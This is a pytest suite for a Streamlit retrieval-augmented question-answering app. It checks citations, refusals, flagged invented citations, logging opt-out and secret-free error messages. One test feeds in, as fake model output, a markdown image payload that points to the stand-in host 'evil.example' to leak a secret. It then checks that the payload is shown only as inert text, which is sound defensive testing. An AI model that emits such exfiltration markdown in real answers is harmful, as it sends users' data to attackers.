"""Drives the real Streamlit script headlessly (streamlit.testing) with fake services."""
from contextlib import nullcontext
from pathlib import Path

import pytest
import streamlit as st
from streamlit.testing.v1 import AppTest

import app.services as services_module
from app.services import AppServices
from rag.llm import GenerationError
from tests.fakes import FakeGenerator

SCRIPT = str(Path(__file__).resolve().parent.parent / "app" / "streamlit_app.py")
GOOD = {"sufficient_evidence": True, "answer": "Security is shared between AWS and the customer [S1].",
        "used_sources": ["S1"]}


@pytest.fixture
def make_app(corpus, monkeypatch):
    def build(generator):
        st.cache_resource.clear()
        monkeypatch.setattr(services_module, "build_services", lambda: AppServices(
            lambda: nullcontext(corpus.db), corpus.embedder, corpus.collection, generator))
        at = AppTest.from_file(SCRIPT, default_timeout=30)
        at.run()
        assert not at.exception
        return at

    return build


def ask(at, text):
    at.text_area(key="question").set_value(text)
    next(b for b in at.button if b.label == "Ask").click()
    at.run()
    return at


def test_answer_with_citations_and_sources(make_app):
    at = ask(make_app(FakeGenerator(GOOD)), "shared responsibility model security AWS")
    assert not at.exception
    assert any("shared between AWS" in t.value for t in at.text)
    labels = [e.label for e in at.expander]
    assert any(l.startswith("[S1] Security Doc") and "page 1" in l for l in labels)
    assert [m.label for m in at.metric] == ["Retrieval", "End to end", "Model"]


def test_unsupported_question_shows_safe_message_and_no_citations(make_app):
    refusal = {"sufficient_evidence": False, "answer": "", "used_sources": []}
    at = ask(make_app(FakeGenerator(refusal)), "Does AWS guarantee employment?")
    assert any("could not find enough information" in i.value for i in at.info)
    assert not any(e.label.startswith("[S") for e in at.expander)


def test_fabricated_citation_is_flagged_to_the_user(make_app):
    raw = {**GOOD, "answer": "Shared [S1] and invented [S9].", "used_sources": ["S1", "S9"]}
    at = ask(make_app(FakeGenerator(raw)), "shared responsibility model security AWS")
    assert any("S9" in w.value for w in at.warning)


def test_model_output_is_never_rendered_as_markdown(make_app):
    """Reference-style image + protocol-relative URL slips past regex sanitizing; plain-text rendering is the defense."""
    payload = "Fact [S1].\n\n![x][r]\n\n[r]: //evil.example/leak?d=secret"
    at = ask(make_app(FakeGenerator({**GOOD, "answer": payload})), "shared responsibility model security AWS")
    assert any("evil.example" in t.value for t in at.text)  # shown as inert text
    assert not any("evil.example" in m.value for m in at.markdown)  # never passed to the markdown renderer
    assert not any("evil.example" in w.value for w in at.warning)


def test_question_is_logged_by_default(make_app, corpus):
    ask(make_app(FakeGenerator(GOOD)), "shared responsibility model security AWS")
    assert corpus.db.execute("SELECT count(*) FROM questions").fetchone()[0] == 1


def test_logging_can_be_disabled(make_app, corpus):
    at = make_app(FakeGenerator(GOOD))
    at.sidebar.checkbox[0].uncheck()
    ask(at, "shared responsibility model security AWS")
    assert corpus.db.execute("SELECT count(*) FROM questions").fetchone()[0] == 0


def test_empty_question_warns(make_app):
    at = ask(make_app(FakeGenerator(GOOD)), "   ")
    assert any("type a question" in w.value for w in at.warning)


def test_model_outage_shows_visible_error_without_secrets(make_app):
    err = GenerationError("language model request failed (AuthenticationError)")
    at = ask(make_app(FakeGenerator(error=err)), "shared responsibility model security AWS")
    assert any("language model is unavailable" in e.value for e in at.error)
    assert not any("sk-" in e.value for e in at.error)


def test_database_outage_shows_visible_error(corpus, monkeypatch):
    import psycopg

    def boom():
        raise psycopg.OperationalError("password=SECRET123")

    st.cache_resource.clear()
    monkeypatch.setattr(services_module, "build_services", lambda: AppServices(
        boom, corpus.embedder, corpus.collection, FakeGenerator(GOOD)))
    at = AppTest.from_file(SCRIPT, default_timeout=30)
    at.run()
    ask(at, "anything")
    assert any("database is unavailable" in e.value for e in at.error)
    assert not any("SECRET123" in e.value for e in at.error)


def test_keyword_method_and_example_buttons(make_app):
    at = make_app(FakeGenerator(GOOD))
    at.sidebar.radio[0].set_value("keyword")
    ask(at, "shared responsibility model security AWS")
    assert any("keyword score" in c.value for c in at.caption)
